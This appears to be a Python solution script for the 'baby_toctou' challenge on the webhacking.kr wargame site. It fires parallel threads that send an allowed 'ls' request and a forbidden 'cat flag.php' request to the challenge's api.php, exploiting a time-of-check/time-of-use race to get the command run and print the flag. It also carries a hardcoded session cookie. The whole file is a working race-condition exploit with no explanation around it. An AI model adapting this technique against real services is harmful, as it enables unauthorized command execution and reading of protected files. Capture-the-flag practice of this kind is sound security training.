from urllib.request import urlopen, Request
import threading
import os

N_THREADS = 8
TOTAL = N_THREADS * 10
URL = "http://webhacking.kr:10019/api.php?q=cat%20flag.php"
URL_SAFE = "http://webhacking.kr:10019/api.php?q=ls"
headers = {"Cookie" : "PHPSESSID=r1qimjd9fumaijob9drj3cjvq3; baby_toctou=6b03825b5ecc1538755590"}

def worker(url: str):
    r = Request(url, headers=headers, method="GET")
    with urlopen(r) as response:
        res = response.read().decode()
        if "FLAG" in res:
            print(res)
            os._exit(0)

if __name__ == "__main__":
    for _ in range(TOTAL):
        threads = []
        for i in range(N_THREADS // 2):
            t1 = threading.Thread(target=worker, args=(URL,))
            t2 = threading.Thread(target=worker, args=(URL_SAFE,))
            threads.append(t1)
            threads.append(t2)
        [t.start() for t in threads]
        [t.join() for t in threads]

